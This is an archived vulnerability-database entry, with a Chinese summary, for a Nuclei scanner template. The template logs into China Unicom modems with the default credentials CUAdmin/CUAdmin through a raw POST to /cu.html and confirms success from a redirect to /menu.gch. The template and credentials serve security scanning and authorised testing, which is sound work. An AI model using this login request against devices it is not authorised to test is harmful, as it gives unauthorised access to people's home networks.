---
title: 'chinaunicom-default-login: China Unicom Modem Default Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: China Unicom Modem Default Login
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/chinaunicom/chinaunicom-default-login.yaml
biupoc_url: https://poc.biu.life/ti/7tdcd0mwjjBcPs9Pn4Ew_weeaT3SAKnEpxcu7_esUx8alRRtuY0MTtX71WIDY_b6mIpxkSMn_qti8wyNOd7cPzgOrqK2ktY
references:
- https://router-network.com/china-unicom/china-unicom-192-168-1-1
- https://router-network.com/china-unicom-router-login
- https://www.reddit.com/r/beijing/comments/a06nob/need_help_with_china_unicom_router_login/
- https://github.com/8764zui/-China-Unicom-vn009
- https://unicomlink.com/driver-files/Router%20Manual%20Final.pdf
- https://www.cleancss.com/router-default/Unicom
- https://www.router-switch.com/faq/what-are-default-username-and-passwords-for-logging-into-an-ont.html
- https://router-network.com/vi/china-unicom-router-login
- https://en.ipshu.com/isp/3
- https://github.com/0xmaximus/final_freaking_nuclei_templates
---

# chinaunicom-default-login: China Unicom Modem Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/7tdcd0mwjjBcPs9Pn4Ew_weeaT3SAKnEpxcu7_esUx8alRRtuY0MTtX71WIDY_b6mIpxkSMn_qti8wyNOd7cPzgOrqK2ktY) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：China Unicom Modem Default Login
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Default login credentials were discovered for a China Unicom modem.

## PoC

```yaml
id: chinaunicom-default-login

info:
  name: China Unicom Modem Default Login
  author: princechaddha
  severity: high
  description: Default login credentials were discovered for a China Unicom modem.
  classification:
    cwe-id: CWE-798
  metadata:
    max-request: 1
  tags: chinaunicom,default-login,vuln

http:
  - raw:
      - |
        POST /cu.html HTTP/1.1
        Host: {{Hostname}}

        frashnum=&action=login&Frm_Logintoken=1&Username={{username}}&Password={{password}}&Username=&Password=

    attack: pitchfork
    payloads:
      username:
        - CUAdmin
      password:
        - CUAdmin

    matchers-condition: and
    matchers:
      - type: status
        status:
          - 302

      - type: word
        words:
          - "/menu.gch"
        part: header
# digest: 4a0a00473045022100a67abc1470907a5aa30093e7fe3b96a2d339f89f6cb2d04b4b6cb5ad242b8e5302205159eb24ccfa4a0bdacf2b0d5a62b290f6def90a448033838d302bc32abc5010:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_chinaunicom-default-login-china-unicom-modem-default-login.yaml`](../../pocs/2025/2025_chinaunicom-default-login-china-unicom-modem-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/chinaunicom/chinaunicom-default-login.yaml
- https://router-network.com/china-unicom/china-unicom-192-168-1-1
- https://router-network.com/china-unicom-router-login
- https://www.reddit.com/r/beijing/comments/a06nob/need_help_with_china_unicom_router_login/
- https://github.com/8764zui/-China-Unicom-vn009
- https://unicomlink.com/driver-files/Router%20Manual%20Final.pdf
- https://www.cleancss.com/router-default/Unicom
- https://www.router-switch.com/faq/what-are-default-username-and-passwords-for-logging-into-an-ont.html
- https://router-network.com/vi/china-unicom-router-login
- https://en.ipshu.com/isp/3
- https://github.com/0xmaximus/final_freaking_nuclei_templates
